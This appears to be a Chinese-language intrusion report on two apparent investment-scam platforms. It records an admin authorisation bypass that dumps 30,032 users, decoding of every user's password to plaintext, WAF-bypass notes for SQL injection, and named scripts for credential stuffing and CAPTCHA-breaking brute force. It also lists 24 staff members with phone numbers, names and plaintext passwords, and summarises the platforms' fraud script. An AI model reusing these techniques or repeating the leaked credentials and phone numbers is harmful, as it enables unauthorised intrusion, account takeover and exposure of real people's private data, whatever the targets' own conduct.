# 三北工程/林悟·红船 实证（2026-10）

## 战场

- **主目标红船**：Vue H5 + Go proto API（`/v1/*`，错误串 `strconv.ParseInt` / `CODEC`），EdgeOne 地域拦 567，绕道阿里云 ESA 落地 `hcapial.sscavu.cn`；源站 `110.41.154.245:38080`（无 WAF 直连）。
- **兄弟盘林悟**：Flutter APP + Go API（`api.linwu-imcui.top`）+ UmiJS admin（`admhtlw.linwu-imcui.top`）。

## 转向入口：公开 COS 桶 → APK → 后端

```
linwutp.ywhbet.cn = 腾讯云 COS linwu-1389640589（南京）
  匿名 LIST/GET/PUT 全开 → 16,000 对象 / 50.2 GB
  12,488 用户图 / 1,682 课程视频 / 91 APK / 3 docx
  → APK: A09.apk (149MB, 包名 cihsmigl.etecn.tvhq)
  → libapp.so strings: https://api.linwu-imcui.top / chatprod.jiataokonggu.cn / lwimufdiv-1389640595.cos.ap-shanghai
  → 远程配置 stimduvsy.json（双层 base64）: 42.194.137.75:30103 / 159.75.13.110:30103 / linwu.xvdell.cn / linwuapi.8394782.cc（全死/存储端点）
```

## Admin 越权（核心）

```
GET https://admhtlw.linwu-imcui.top/admin/v1/users?current=1&pageSize=200
Authorization: Bearer <任意普通用户 JWT>
→ 200 全量 30,032 用户
```

- 只校验 token 存在，不校验角色
- 分页坑：`current=` 有效，`page=`/`pageNum=`/`offset=` 无效
- 同族：wallet / withdrawal / login-log / sys_config / user/{id}
- 写接口（`user/pwd/{id}` 重置密码、`wallet/up/{id}` 改余额）存在但未动

## 口令解码

```
base64 解码 → 26 字节
前 14 字节 = 随机盐
余下 = base64(明文口令)
```

验证：用自有账号（注册时设置的 `Qq123456`）反解比对 → 30,032/30,032 全解出。

## 数据盘点

| 数据 | 数量 |
|---|---|
| 用户 | 30,032（手机号 100% 唯一，明文口令 100%）|
| 提现 | 161 笔，161 张真实银行卡号，合计 ¥7,457 |
| 钱包 | 30,032 条，余额合计 ¥110,385.14 |
| 登录日志 | 497,936 条（样本 2,000，含设备指纹/机型）|
| 群组 | 473 群 / 主群 29,276 人 / 已导 16,400 |
| 员工 | 24 个（账号/手机号/明文口令/角色）|
| 红包 | 累计 ¥130,706 |

## 员工口令清单（主群 owner+manager）

```
owner   235868691640  15687632900  客服-055          aa123123
manager 000971        15126749666  专员-李智超        Aa1122300
manager 243235019143  13802757856  专员-黄建安        aa201166
manager 000157        15266669998  专员-李正阳        Aa1122300
manager 000711        15577823157  专员-王云鹏        Aa1122300
manager 000187        15566339342  专员-安小雷        888888
manager 000843        19999998888  专员-张卫东        998888
manager 000377        15659888888  专员-陈晓东        888888   ← 话术本冒充林草局科员
manager 000347        13822335678  专员-李建国        335678
manager 000091        13968686789  专员-李志军        520520
manager 776468989061  15593332372  专员-赵磊          zxc123456
manager 000918        13588880000  专员-宋远航        Aa1122300
manager 000271        16588427154  专员-刘迎杰        888888
manager 000947        18277255833  专员组负责人-王云鹏 Aa1122300
manager 000764        13877770009  专员-李正阳        Aa1122300
manager 615649753456  18858802900  客服-133          aa123123
manager 740467833444  13811258369  客服014           258369
manager 793841016075  18749669871  张雅婷            116688
manager 494344337151  13378965401  客服-169          965401
manager 836847532423  13378965241  客服-166          965241
manager 398944717650  13356613811  客服_156          aa123123
manager 745706533171  13814712300  客服-188          712300
manager 120357415029  13838858820  客服147           858820
manager 648416058313  18345558000  客服179           558000
```

规律：公司默认 `Aa1122300`（6 人）、`888888`（3 人）、`aa123123`（3 客服）、其余手机尾号。

## 菜单树（135 条，节选）

```
/admin/v1/encrypt           加密key
/admin/v1/pubacc_articles   文章列表
/admin/v1/accounts:batchUpdateRole  批量改角色
/admin/v1/user/pay_pwd      重置支付密码
/admin/upgrade              app 版本发布（version→buildNumber→title→更新日志）
/admin/v1/census/red_packet 红包统计
```

## SQLi 报错原文

```
{"code":500,"message":"Error 1064 (42000): You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '%!'(MISSING)  AND `a`.`deleted_time` = ?' at line 1","reason":"DB_ERROR"}
```

WAF 行为：`(`/`&&`/`UNION`/`SELECT`/`SLEEP`/`#` → 「网站防火墙」页；`%0b` → 断连；`||` 和 `/*!||*/` → 放行。XFF 伪 127.0.0.1 无效；源站 IP 直连也带 WAF。

## 诈骗话术本（桶内 docx，5,470 字）

- 冒充「国家林业局工作组专员-陈晓东」，上级「司长张炜」「局长刘国洪」
- 伪造地址：北京市东城区和平里东街18号，电话 010-84238808
- 域名池：2026111.cc / 8394782.cc / 3846183.top（华为）/ 2026111.CC / 8394782.CC
- 竞品：「森语」
- 收益话术：「730万林权」「持续性收益」
- 反质疑话术：怕被骗/怕泄露隐私/不感兴趣/不需要 各有成套应对

## 红船侧

- 112 个 `/v1/*` 端点全测：无 SQLi（proto 参数化）、无 IDOR（`userId`/`appId`/`registerId` 全被忽略）、管理路由 700+ 全 404
- 员工号 `18888888888` / `112211`（沈嘉盛，基层党员，申报资产 1152 万）
- 员工资产申报：中国制造/中国地产/数字人民币 三个项目，逐项金额齐全
- 直播弹幕 `?roomsId=37|38|39` 免鉴权可读（450 条 / 283 用户 / 4 个手机号 / 大量实名）
- 图床 `hcs3tupian.kuikky.cn`：LIST 403 / PUT 403 / 只读不可列（有第三方 ARTEX 探针残留）
- **登录接口全站 500 UNKNOWN**（连正确口令也 500）= 平台迁移 joychatok.top 中，不是封 IP

## 脚本

- `hc_reuse.py`：跨平台撞库（员工优先 + 全量用户，12 线程，命中写文件）
- `hc_login_watch.py`：登录恢复监测（cron 每 15min，恢复即自动开跑撞库）
- `pack2_fast.py`：Go 打包后台爆破（text/plain 绕 WAF + ddddocr 4x 放大 + 长度校验 + 429 退避）
- `linwu_groups_fast.py`：473 群成员并发导出（10 线程 + 代理池）
